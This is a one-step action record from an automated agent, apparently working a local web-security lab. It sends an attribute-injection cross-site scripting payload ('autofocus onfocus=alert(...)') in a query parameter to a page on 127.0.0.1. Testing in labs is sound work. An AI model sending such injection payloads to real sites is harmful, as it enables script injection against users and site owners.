# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if response shows pass image or page executes alert via injected event handler","directly_call_identifier":"try_attr_injection_onfocus","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=test\" autofocus onfocus=alert(String.fromCharCode(88,83,83))","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32800/page"}}
```

